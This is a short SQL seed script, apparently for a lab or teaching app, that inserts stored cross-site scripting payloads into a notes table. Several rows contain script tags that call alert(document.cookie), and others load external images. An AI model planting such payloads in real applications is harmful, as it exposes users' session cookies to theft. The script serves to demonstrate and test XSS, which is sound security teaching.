-- XSS Almacenados
insert into nota(id_usuario, contenido) values
	(1, '<script>alert(1)</script>'),
	(1, '<img src="https://httpcats.com/200.jpg">'),
	(1, '<img src="https://httpcats.com/301.jpg">'),
	(1, '<script>alert(document.cookie)</script>'),
	(2, '<script>alert(document.cookie)</script>'),
    (3, '<script>alert(document.cookie)</script>')
;
